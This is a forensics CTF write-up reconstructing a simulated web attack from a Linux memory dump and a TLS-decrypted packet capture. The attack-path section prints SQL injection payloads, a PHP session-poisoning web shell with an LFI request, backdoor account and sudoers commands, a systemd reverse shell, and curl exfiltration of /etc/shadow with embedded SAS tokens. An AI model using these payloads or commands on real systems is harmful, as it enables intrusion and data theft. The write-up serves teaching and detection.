# Undead - Forensics CTF Writeup

> **Challenge Category:** Forensics  
> **Difficulty:** Medium/Hard  
> **Tools Used:** Volatility 3, Wireshark, Azure CLI, Volatility Symbol Tables

## Table of Contents
- [Challenge Overview](#challenge-overview)
- [Initial Analysis](#initial-analysis)
- [Memory Dump Analysis](#memory-dump-analysis)
- [Forensic Investigation](#forensic-investigation)
- [Decrypting TLS Traffic](#decrypting-tls-traffic)
- [CTF Questions and Answers](#ctf-questions-and-answers)
- [Attack Path Summary](#summary-of-the-attack-path)
- [Key Takeaways](#key-takeaways)

---

## Challenge Overview

The challenge provides two key artifacts:
- **PCAP file** - Network traffic capture
- **Memory dump** - Linux system memory snapshot

Our goal is to analyze both artifacts to understand the attack chain and answer 16 forensic questions.

---

## Initial Analysis

### PCAP Reconnaissance

Upon opening the PCAP file, we immediately observe:
- MySQL traffic patterns indicating potential SQL injection
- Extensive TLS encrypted traffic
- Suspicious network behavior patterns

### TLS Decryption Feasibility

The critical discovery comes from examining the TLS handshake. In the **Server Hello** message, we identify the cipher suite:

```
TLS_RSA_WITH_AES_256_GCM_SHA384
```

**Why this matters:**
- The **RSA** component indicates the Key Exchange Algorithm
- TLS version 1.2 is in use
- RSA key exchange (unlike ECDHE) allows passive decryption if we possess the server's private key
- This means the encrypted traffic can potentially be decrypted!

![TLS Cipher Suite Analysis](images/Pasted%20image%2020260327101613.png)

---

## Memory Dump Analysis

We cannot advance further in the PCAP without the decryption key, so let's start analyzing the memory image.

### Identifying the Operating System

First, we attempt to identify the OS using Volatility's `windows.info` plugin:

![Windows Info Plugin Attempt](images/Pasted%20image%2020260226001932.png)

The plugin fails, indicating this is not a Windows memory image. Let's try the `banner` plugin for Linux systems:

```bash
vol3 -f memory.dump banner
```

![Banner Plugin Success](images/Pasted%20image%2020260327093116.png)

**Success!** We've confirmed this is a Linux memory dump.

### Finding the Volatility Symbol Table

To properly analyze a Linux memory dump, we need the correct symbol table (profile) for the specific kernel version. We search the [AbyssWatcher repository](https://github.com/Abyss-W4tcher/volatility3-symbols):

![AbyssWatcher Symbol Search](images/Pasted%20image%2020260226004008.png)

![Symbol Table Located](images/Pasted%20image%2020260226004236.png)

**Excellent news!** The symbol table exists and can be downloaded directly:

![Symbol Table Download Option 1](images/Pasted%20image%2020260226003703.png)
![Symbol Table Download Option 2](images/Pasted%20image%2020260226004437.png)

### Building Symbol Table from Scratch (Alternative Method)

**Author's Note:** During the CTF, I initially told players the symbol table wouldn't be available because the kernel was very recent (only 11 days old at the time). I recommended building it from scratch. While the table does exist, here's the process for building your own symbol table for educational purposes:

![Building Custom Symbol Table](images/2026-02-27%2014-34-01.mp4)

**Steps to build a custom symbol table:**
1. Identify the exact kernel version from the memory dump
2. Download matching kernel source and debug symbols
3. Use Volatility's `dwarf2json` tool to generate the symbol table
4. Place the generated JSON file in Volatility's symbols directory

---
## Forensic Investigation

### Process Analysis

Now let's begin our analysis. We start by examining the process list:

```bash
vol3 -f memory.dump linux.pslist
```

![Process List](images/Pasted%20image%2020260327093635.png)

Although the process list seems crowded, there is nothing immediately suspicious. No obvious malicious process names or unusual parent-child relationships.

### Command History Analysis

Let's check the bash command history to see what commands were executed:

```bash
vol3 -f memory.dump linux.bash
```

![Command History](images/Pasted%20image%2020260327094006.png)

Only two commands appear, both related to creating the memory image itself. This suggests the attacker may have cleared their tracks or used other methods to avoid command history logging.

### Environment Variables - The Smoking Gun

After trying various Volatility plugins, the breakthrough comes from examining environment variables:

```bash
vol3 -f memory.dump linux.envars
```

![Environment Variables](images/Pasted%20image%2020260327094241.png)

**Critical Discovery!** The attacker has hidden the credentials for their exfiltration server in environment variables:

```bash
AZURE_STORAGE_ACCOUNT=https://exfiltrated35578402.blob.core.windows.net/spookyexfiltrated
AZURE_SAS_TOKEN=se=2026-02-07T23%3A59%3A59Z&sp=rlc&spr=https&sv=2022-11-02&ss=b&srt=sco&sig=v7sn2G%2BUofVKEhSDkAj1x474Dx8xDHs6LtjHqPQvcn8%3D
```

**What are these?**
- **AZURE_STORAGE_ACCOUNT:** The URL of an Azure Blob Storage container where stolen data is stored
- **AZURE_SAS_TOKEN:** A Shared Access Signature token providing time-limited access to the storage

### Accessing the Exfiltrated Data

Let's use Azure CLI to list what the attacker uploaded:```bash
az storage blob list \
    --container-name spookyexfiltrated \
    --account-name exfiltrated35578402 \
    --sas-token "?se=2026-02-07T23%3A59%3A59Z&sp=rlc&spr=https&sv=2022-11-02&ss=b&srt=sco&sig=v7sn2G%2BUofVKEhSDkAj1x474Dx8xDHs6LtjHqPQvcn8%3D" \
    --output table
```

![Blob Storage Contents](images/Pasted%20image%2020260327095024.png)

**Note:** The SAS token shown above is different from the one in the environment variables because the original token had expired by the time I wrote this writeup. SAS tokens have expiration dates (`se=` parameter) for security.

### Downloading the Exfiltrated Data

```bash
az storage blob download \
    --container-name spookyexfiltrated \
    --name "backup-2026-01-31 (4).zip" \
    --file backup_downloaded.zip \
    --account-name exfiltrated35578402 \
    --sas-token "?sp=rl&st=2026-03-27T08:33:03Z&se=2026-03-27T16:48:03Z&spr=https&sv=2024-11-04&sr=c&sig=X5%2FtwOy0pVaOh0J3V8UlEqQNcY%2BpES77YupN0kHVrzg%3D"
```

This confirms the attacker successfully exfiltrated data from the compromised system.

---

## Decrypting TLS Traffic

### Finding the Private Key

The PCAP contains TLS 1.2 encrypted traffic. Since we identified that the cipher suite uses RSA key exchange (not ECDHE), we can decrypt the traffic if we can find the server's private key.



![Certificate Search](images/Pasted%20image%2020260327100857.png)

**Success!** We've located the private key file in the memory dump. We can extract it using Volatility's file extraction capabilities.

### Configuring Wireshark for TLS Decryption

Once you have the private key file, follow these steps to decrypt the TLS traffic in Wireshark:

1. Open Wireshark and go to **Edit** → **Preferences**
2. Expand **Protocols** on the left sidebar
3. Scroll down to **TLS** (or **SSL** in older Wireshark versions)
4. Find the **RSA keys list** field and click **Edit**
5. Click the **+** (plus) icon to add a new entry with these values:
   - **IP Address:** The server's IP (or use `any` to match all IPs)
   - **Port:** `443` for HTTPS (or use `any` to match all ports)
   - **Protocol:** `http` (tells Wireshark how to dissect the decrypted data)
   - **Key File:** Browse and select your extracted `.pem` or `.key` file
   - **Password:** Leave blank unless the key file is password-protected
6. Click **OK** to save the entry
7. Click **OK** again to close Preferences

**Result:** Wireshark will now automatically decrypt the TLS traffic, revealing the plaintext HTTP requests and responses!

---

## CTF Questions and Answers

With the TLS traffic decrypted and the memory dump analyzed, we can now answer all 16 challenge questions:

---
### Question 1/16: What is the attacker's IP address?

**Answer:** `172.19.0.1`

![Attacker IP and Nmap Scan](images/Pasted%20image%2020260327103814.png)

**Analysis:** By examining the PCAP, we can identify the source IP of the attack traffic. The presence of nmap scan patterns (sequential port probing, SYN scans) confirms this is the attacker's machine performing reconnaissance.

---

### Question 2/16: What is the vulnerable website's IP address?

**Answer:** `172.19.0.3`

**Analysis:** This is the destination IP receiving the attack traffic. All malicious requests target this web server.

---

### Question 3/16: What is the session ID of the last poisoned session?

![Session ID in Traffic](images/Pasted%20image%2020260327104837.png)

**Answer:** `6bffe1df7482c704fe3f4308afaacec3`


---

### Question 4/16: What programming language did the attacker use to automate the attack?

**Answer:** `python`

![Python User-Agent Header](images/Pasted%20image%2020260327122114.png)

**Analysis:** The HTTP User-Agent header reveals `python-requests/2.32.5`, indicating the attacker used Python with the popular `requests` library to automate their SQL injection and exploitation.

---

### Question 5/16: Why does the SQL injection payload `' OR SLEEP(3)#` result in approximately 6 seconds delay instead of 3 seconds?

**Accepted Answers:**
- "2 rows"
- "two rows"  
- "2 users"
- "two users"
- "executes twice"

**Explanation:** The SQL query returns 2 rows (likely 2 users in the database), and the `SLEEP(3)` function executes once for each row. Therefore: 2 rows × 3 seconds = 6 seconds total delay.

**Author's Note:** This question is somewhat "guessy" since it requires understanding the database schema. In a real forensic investigation, you would add a delta time column in Wireshark to measure the exact delay between request and response.

---

### Question 6/16: Which parameter in login.php is vulnerable to SQL injection: username or password?

**Answer:** `password`

![Vulnerable Password Parameter](images/Pasted%20image%2020260327123343.png)

**Analysis:** By examining the POST requests, we can see the SQL injection payloads are being inserted into the `password` parameter, not the `username` parameter.

---

### Question 7/16: What SQL comment character successfully bypasses the filter to terminate the query?

**Answer:** `hash` (the `#` character)

**Example payload:**
```sql
' OR IF(SUBSTRING((SELECT value_text FROM system_info WHERE key_name='session_path'),16,1)='a',SLEEP(2),0)#
```

**Analysis:** The attacker uses `#` (URL-encoded as `%23`) to comment out the rest of the SQL query. This is the MariaDB/MySQL comment syntax. The application likely filters `--` (double dash) comments but forgot to filter `#`.

---

### Question 8/16: What is the complete session path stored in the system_info table? (full path)

**Answer:** `/opt/custom_app/sessions`

![Session Path Extraction](images/Pasted%20image%2020260327124603.png)

**Analysis:** The attacker used time-based blind SQL injection to extract this path character by character from the `system_info` table. This information is crucial for the next phase of the attack (session poisoning).

---

### Question 9/16: What is the session file naming format? (use [ID] as placeholder)

**Answer:** `sess_[ID]`

**Analysis:** This is the standard PHP session file naming convention. Session files are stored as `sess_` followed by the session ID. You can see this format in the LFI payloads in the screenshot above.

---

### Question 10/16: What PHP function is injected into the session to enable command execution?

**Answer:** `system`

![System Function Injection](images/Pasted%20image%2020260327130750.png)

**Attack Explanation:**

The attacker exploited a session poisoning vulnerability. Here's how it works:

**Step 1: Session Poisoning**

The attacker sent a POST request to `login.php` with malicious input:
```php
username: <?php system(whoami); ?>
```

**Step 2: Vulnerable Code**

The application has insecure code like this:
```php
<?php
session_start();
$_SESSION['username'] = $_POST['username']; // DANGEROUS! No sanitization
?>
```

**Step 3: Session File Creation**

PHP writes the session data to disk at `/opt/custom_app/sessions/sess_[SESSION_ID]`:
```
username|s:24:"<?php system(whoami); ?>";
```

At this point, the PHP code is just text in a file—it hasn't executed yet.

**Step 4: Local File Inclusion (LFI)**

The attacker triggers execution using an LFI vulnerability:
```
GET /index.php?page=....//....//opt/custom_app/sessions/sess_28ff1cf2d1569a818a2874f8af195882
```

**Step 5: Code Execution**

When PHP's `include()` or `require()` function loads the session file, it doesn't care that it's a session file—it sees `<?php ... ?>` tags and executes the code. The `system(whoami)` command runs, and the output (`www-data`) is displayed on the webpage.

---

### Question 11/16: What user does the RCE execute commands as?

**Answer:** `www-data`

![RCE User Context](images/Pasted%20image%2020260327133035.png)

**Analysis:** The web server process runs as the `www-data` user (standard for Apache/Nginx on Debian/Ubuntu). All commands executed through the web shell inherit these limited privileges.

---

### Question 12/16: What is the name of the backdoor user created for persistence?

**Answer:** `sysupdate`

![Backdoor User Creation 1](images/Pasted%20image%2020260327134455.png)
![Backdoor User Creation 2](images/Pasted%20image%2020260327134502.png)

**Attack Details:**

The attacker attempted to create a persistent backdoor user with these characteristics:
- **Username:** `sysupdate` (disguised as a system service)
- **Password:** `Update@2026!`
- **Privileges:** Added to sudoers with `NOPASSWD:ALL`
- **SSH Access:** Added SSH public key to `/root/.ssh/authorized_keys`
- **Systemd Service:** Created `system-update.service` for persistence

**Author's Note:** There's a logical inconsistency in the challenge here. The web server runs as `www-data`, which normally cannot:
- Run `useradd` to create users
- Modify `/etc/sudoers.d/` files
- Write to `/root/.ssh/` directory
- Create systemd services

In a realistic scenario, the attacker would need to exploit a privilege escalation vulnerability first. I forgot to include this step in the challenge, making it somewhat unrealistic. Consider this a lesson in threat modeling—always verify that attack paths are technically feasible!

---

### Question 13/16: What environment variable is exported to store the Azure Storage account URL?

**Answer:** `azure_storage_account`

---

### Question 14/16: What environment variable is exported to store the Azure SAS token?

**Answer:** `azure_sas_token`

**Evidence from Memory Dump:**

We found these environment variables in the Volatility analysis (see Forensic Investigation section above).

**Evidence from PCAP:**

![Azure Storage Account in PCAP](images/Pasted%20image%2020260327135720.png)
![Azure SAS Token in PCAP](images/Pasted%20image%2020260327135748.png)

**Attack Context:**

The attacker set up these environment variables to prepare for data exfiltration:

![Curl Upload Command 1](images/Pasted%20image%2020260327135510.png)
![Curl Upload Command 2](images/Pasted%20image%2020260327135631.png)

The attacker then used `curl` with these variables to upload stolen data to Azure Blob Storage:
```bash
curl -X PUT "$AZURE_STORAGE_ACCOUNT/backup.zip?$AZURE_SAS_TOKEN" \
     -H "x-ms-blob-type: BlockBlob" \
     --data-binary @/tmp/backup.zip
```

---

### Question 15/16: What is the MITRE ATT&CK technique ID for the SQL injection attack used? (format: T####)

**Answer:** `T1190` (Exploit Public-Facing Application)

**MITRE ATT&CK Reference:**
- **Technique:** T1190 - Exploit Public-Facing Application
- **Tactic:** Initial Access
- **Description:** Adversaries may attempt to exploit a weakness in an Internet-facing host or system to initially access a network.

**Why T1190?** The attacker exploited a SQL injection vulnerability in a public-facing web application (`login.php`) to gain initial access to the system.

---

### Question 16/16: What type of key exchange is used that allows traffic decryption?

**Answer:** `rsa`

**Technical Explanation:**

In SSL/TLS, there are two main key exchange methods with very different security properties:

#### RSA Key Exchange (Used in this challenge)
- Client generates a "Pre-Master Secret"
- Client encrypts it with the server's **RSA public key**
- Client sends encrypted secret to server
- Server decrypts with its **RSA private key**
- Both derive session keys from the Pre-Master Secret

**Security Implication:** If you possess the server's RSA private key, you can:
1. Decrypt the Pre-Master Secret from the PCAP
2. Derive the session keys
3. Decrypt all traffic in the capture

This is why we could decrypt the PCAP!

#### Diffie-Hellman Key Exchange (DHE/ECDHE)
- Uses ephemeral (temporary) keys that change for every session
- Server's private key is only used for **signing**, not encryption
- Even with the server's private key, you **cannot** decrypt past traffic

**Security Property:** This is called **Perfect Forward Secrecy (PFS)**. Even if the server's private key is compromised later, past communications remain secure.

**Modern Best Practice:** Always use ECDHE cipher suites (e.g., `TLS_ECDHE_RSA_WITH_AES_256_GCM_SHA384`) to ensure Perfect Forward Secrecy.

---
---

## Summary of the Attack Path

This section provides a high-level overview of the complete attack chain, mapped to the MITRE ATT&CK framework.

### Phase 1: Reconnaissance via Blind SQL Injection

**MITRE ATT&CK:** T1059.006 (Command and Scripting Interpreter: Python)

**Tools Used:** Custom Python script with `requests` library (User-Agent: `python-requests/2.32.5`)

**Objective:** Map the server's internal file structure to enable the next phase of the attack.

**Technique:** Time-Based Blind SQL Injection

The attacker exploited a SQL injection vulnerability in the `password` parameter of `login.php`. Since the application didn't return database contents directly, they used a time-based technique:

```sql
' OR IF(SUBSTRING((SELECT value_text FROM system_info WHERE key_name='session_path'),1,1)='/', SLEEP(2), 0)#
```

**How it works:**
- If the first character of `session_path` is `/`, the database sleeps for 2 seconds
- If not, it returns immediately
- By measuring response times, the attacker extracts data character by character

**Intelligence Gathered:**
- Session storage path: `/opt/custom_app/sessions/`
- Session file naming format: `sess_[SESSION_ID]`
- Database structure and table names

**Why this matters:** This information is crucial for the session poisoning attack in Phase 2.

---

### Phase 2: Initial Access & Session Poisoning

**MITRE ATT&CK:** T1190 (Exploit Public-Facing Application)

**Objective:** Inject malicious PHP code into a session file to enable remote code execution.

**Attack Steps:**

1. **Authentication Bypass**
   ```sql
   password: ' OR 1=1 #
   ```
   This bypasses the login check, allowing the attacker to authenticate without valid credentials.

2. **Session Poisoning**
   ```php
   username: <?php system($_GET['cmd']); ?>
   ```
   The vulnerable application stores user input directly into the session:
   ```php
   $_SESSION['username'] = $_POST['username']; // No sanitization!
   ```

3. **Session File Creation**
   PHP writes the session to disk at `/opt/custom_app/sessions/sess_[ID]`:
   ```
   username|s:29:"<?php system($_GET['cmd']); ?>";
   ```

**Result:** A web shell is now stored on the server's filesystem, waiting to be triggered.

---

### Phase 3: Execution via Local File Inclusion (LFI)

**MITRE ATT&CK:** T1190 (Exploit Public-Facing Application) + T1059.006 (Command and Scripting Interpreter)

**Objective:** Execute the poisoned session file to gain remote code execution.

**LFI Exploitation:**

The application has a vulnerable file inclusion:
```php
$page = $_GET['page'];
include($page . '.php'); // Dangerous!
```

**Bypass Technique:**

The attacker uses path traversal with null byte injection (or similar techniques):
```
GET /index.php?page=....//....//opt/custom_app/sessions/sess_6bffe1df7482c704fe3f4308afaacec3
```

**Execution Flow:**
1. PHP's `include()` loads the session file
2. PHP parser sees `<?php ... ?>` tags and executes the code
3. The `system()` function runs with `www-data` privileges
4. Command output is returned in the HTTP response

**Initial Commands:**
```bash
whoami              # Verify execution context: www-data
id                  # Check user privileges
uname -a            # Identify OS and kernel version
ls -la /tmp         # Search for sensitive files
```

**Key Finding:** The attacker discovered sensitive backup files in `/tmp/` that became targets for exfiltration.

---

### Phase 4: Persistence & Privilege Escalation (Attempted)

**MITRE ATT&CK:** T1136.001 (Create Account: Local Account) + T1053.006 (Scheduled Task/Job: Systemd Service)

**Objective:** Establish persistent access to the compromised system.

**Persistence Mechanisms:**

1. **Backdoor User Creation**
   ```bash
   useradd -m -s /bin/bash sysupdate
   echo 'sysupdate:Update@2026!' | chpasswd
   echo 'sysupdate ALL=(ALL) NOPASSWD:ALL' > /etc/sudoers.d/sysupdate
   ```

2. **SSH Key Installation**
   ```bash
   mkdir -p /root/.ssh
   echo 'ssh-rsa AAAAB3NzaC1yc2E...' >> /root/.ssh/authorized_keys
   chmod 600 /root/.ssh/authorized_keys
   ```

3. **Systemd Service**
   ```bash
   cat > /etc/systemd/system/system-update.service <<EOF
   [Unit]
   Description=System Update Service
   
   [Service]
   ExecStart=/bin/bash -c 'bash -i >& /dev/tcp/172.19.0.1/4444 0>&1'
   Restart=always
   
   [Install]
   WantedBy=multi-user.target
   EOF
   
   systemctl enable system-update.service
   systemctl start system-update.service
   ```

**Challenge Inconsistency:** As noted earlier, these commands require root privileges that `www-data` doesn't have. In a realistic scenario, the attacker would need to exploit a privilege escalation vulnerability (e.g., kernel exploit, SUID binary, sudo misconfiguration) before executing these commands.

---

### Phase 5: Data Exfiltration

**MITRE ATT&CK:** T1567.002 (Exfiltration to Cloud Storage)

**Objective:** Steal sensitive data and upload it to attacker-controlled cloud storage.

**Exfiltration Infrastructure:**
- **Platform:** Azure Blob Storage
- **Account:** `exfiltrated35578402`
- **Container:** `spookyexfiltrated`
- **Access Method:** Shared Access Signature (SAS) token

**Exfiltration Process:**

1. **Environment Setup**
   ```bash
   export AZURE_STORAGE_ACCOUNT="https://exfiltrated35578402.blob.core.windows.net/spookyexfiltrated"
   export AZURE_SAS_TOKEN="se=2026-02-07T23%3A59%3A59Z&sp=rlc&spr=https&sv=2022-11-02&ss=b&srt=sco&sig=v7sn2G%2BUofVKEhSDkAj1x474Dx8xDHs6LtjHqPQvcn8%3D"
   ```

2. **Data Collection**
   ```bash
   cd /tmp
   zip -r backup-2026-01-31.zip /var/www/html /etc/passwd /etc/shadow
   ```

3. **Upload to Azure**
   ```bash
   curl -X PUT "${AZURE_STORAGE_ACCOUNT}/backup-2026-01-31%20(4).zip?${AZURE_SAS_TOKEN}" \
        -H "x-ms-blob-type: BlockBlob" \
        -H "Content-Type: application/zip" \
        --data-binary @backup-2026-01-31.zip
   ```

**Why Azure Blob Storage?**
- Legitimate cloud service (blends in with normal traffic)
- High bandwidth and reliability
- SAS tokens provide time-limited, granular access control
- No authentication credentials needed (token is sufficient)

**Forensic Evidence:**
- Environment variables found in memory dump
- HTTP PUT requests visible in decrypted PCAP
- Blob storage accessible with recovered SAS token

---

### Attack Timeline Summary

```
[Reconnaissance] → [Initial Access] → [Execution] → [Persistence] → [Exfiltration]
     Blind SQLi        Session          LFI + RCE      Backdoor        Azure Upload
                      Poisoning                         User
```

**Total Time:** Likely under 30 minutes for an experienced attacker with automated tools.

**Detection Opportunities:**
- Unusual SQL query patterns (time delays, substring functions)
- Abnormal session file contents
- Path traversal attempts in web logs
- Outbound connections to Azure Blob Storage
- Failed privilege escalation attempts
- Suspicious environment variables in running processes

---

---

## Key Takeaways

### Security Lessons

1. **TLS 1.2 with RSA Key Exchange is Vulnerable to Passive Decryption**
   - Modern applications should use ECDHE cipher suites for Perfect Forward Secrecy
   - Even if your private key is compromised later, past communications remain secure with PFS
   - Recommended: `TLS_ECDHE_RSA_WITH_AES_256_GCM_SHA384` or better yet, TLS 1.3

2. **Never Trust User Input**
   - The vulnerable application stored unsanitized user input directly into sessions
   - Always validate, sanitize, and escape user input
   - Use parameterized queries to prevent SQL injection
   - Implement Content Security Policy (CSP) to prevent code injection

3. **Time-Based Blind SQL Injection Can Extract Sensitive Data**
   - Even without visible error messages, attackers can extract data character by character
   - Implement rate limiting and anomaly detection for unusual query patterns
   - Monitor for queries with `SLEEP()`, `BENCHMARK()`, or similar time-delay functions
   - Use Web Application Firewalls (WAF) to detect and block SQL injection attempts

4. **Session Poisoning + LFI = Remote Code Execution**
   - This attack chain demonstrates how two "medium" vulnerabilities combine into critical RCE
   - Never use `include()` or `require()` with user-controlled input
   - Store sessions in databases or secure storage, not filesystem
   - Implement strict input validation on file path parameters

5. **Environment Variables in Memory Dumps Reveal Secrets**
   - Sensitive credentials (API keys, tokens, passwords) should never be stored in environment variables
   - Use secure secret management solutions (HashiCorp Vault, AWS Secrets Manager, etc.)
   - Implement memory scrubbing for sensitive data
   - Assume memory dumps can be captured by attackers

6. **Azure SAS Tokens Provide Powerful Access**
   - SAS tokens should have minimal permissions (principle of least privilege)
   - Always set short expiration times
   - Use IP restrictions when possible
   - Monitor blob storage access logs for anomalies
   - Rotate tokens regularly

### Forensic Techniques Demonstrated

1. **Volatility 3 for Linux Memory Analysis**
   - `linux.pslist` - Process listing
   - `linux.bash` - Command history extraction
   - `linux.envars` - Environment variable enumeration

2. **Wireshark TLS Decryption**
   - Identifying cipher suites that allow decryption
   - Extracting private keys from memory dumps
   - Configuring RSA key lists for passive decryption
   - Analyzing decrypted HTTP traffic

3. **Azure CLI for Cloud Forensics**
   - Accessing blob storage with SAS tokens
   - Listing and downloading exfiltrated data
   - Understanding cloud-based exfiltration techniques

4. **PCAP Analysis Techniques**
   - Identifying attack patterns (nmap scans, SQL injection)
   - User-Agent analysis for tool identification
   - Time-based attack detection
   - Correlating network traffic with memory artifacts

### MITRE ATT&CK Mapping

| Phase | Technique ID | Technique Name |
|-------|--------------|----------------|
| Reconnaissance | T1595.002 | Active Scanning: Vulnerability Scanning |
| Initial Access | T1190 | Exploit Public-Facing Application |
| Execution | T1059.006 | Command and Scripting Interpreter: Python |
| Persistence | T1136.001 | Create Account: Local Account |
| Persistence | T1053.006 | Scheduled Task/Job: Systemd Service |
| Exfiltration | T1567.002 | Exfiltration to Cloud Storage |

### Defensive Recommendations

**Immediate Actions:**
- Upgrade to TLS 1.3 or use ECDHE cipher suites
- Implement parameterized queries for all database interactions
- Remove or restrict file inclusion functionality
- Implement Web Application Firewall (WAF) rules
- Enable comprehensive logging and monitoring

**Long-Term Improvements:**
- Conduct regular security code reviews
- Implement automated security testing (SAST/DAST)
- Deploy intrusion detection/prevention systems (IDS/IPS)
- Establish security incident response procedures
- Provide security training for developers

**Monitoring & Detection:**
- Alert on unusual SQL query patterns
- Monitor for path traversal attempts
- Track outbound connections to cloud storage services
- Implement anomaly detection for web traffic
- Set up SIEM rules for attack pattern detection

---

## Tools and Resources

### Tools Used in This Analysis
- **Volatility 3** - Memory forensics framework ([GitHub](https://github.com/volatilityfoundation/volatility3))
- **Wireshark** - Network protocol analyzer ([Website](https://www.wireshark.org/))
- **Azure CLI** - Command-line tools for Azure ([Docs](https://docs.microsoft.com/en-us/cli/azure/))
- **AbyssWatcher** - Volatility symbol table repository ([GitHub](https://github.com/Abyss-W4tcher/volatility3-symbols))

### Additional Resources
- [MITRE ATT&CK Framework](https://attack.mitre.org/)
- [OWASP Top 10](https://owasp.org/www-project-top-ten/)
- [Volatility 3 Documentation](https://volatility3.readthedocs.io/)
- [TLS 1.3 Specification (RFC 8446)](https://tools.ietf.org/html/rfc8446)

---

## Conclusion

This CTF challenge demonstrates a realistic multi-stage attack chain that combines several common web vulnerabilities into a critical compromise. The key lesson is that security is only as strong as the weakest link—even "medium severity" vulnerabilities can be chained together for devastating effect.

The forensic analysis required skills in:
- Memory forensics (Volatility)
- Network traffic analysis (Wireshark)
- Cryptography (TLS/SSL)
- Cloud security (Azure)
- Web application security (SQL injection, LFI, session poisoning)

By understanding both the attacker's techniques and the forensic methods to detect them, security professionals can better defend their systems and respond to incidents.

**Challenge Author's Final Note:** While this challenge had some unrealistic elements (the privilege escalation gap), it successfully demonstrated real-world attack techniques and forensic analysis methods. I hope you learned something valuable!

---

*If you found this writeup helpful, consider sharing it with others learning cybersecurity and forensics!*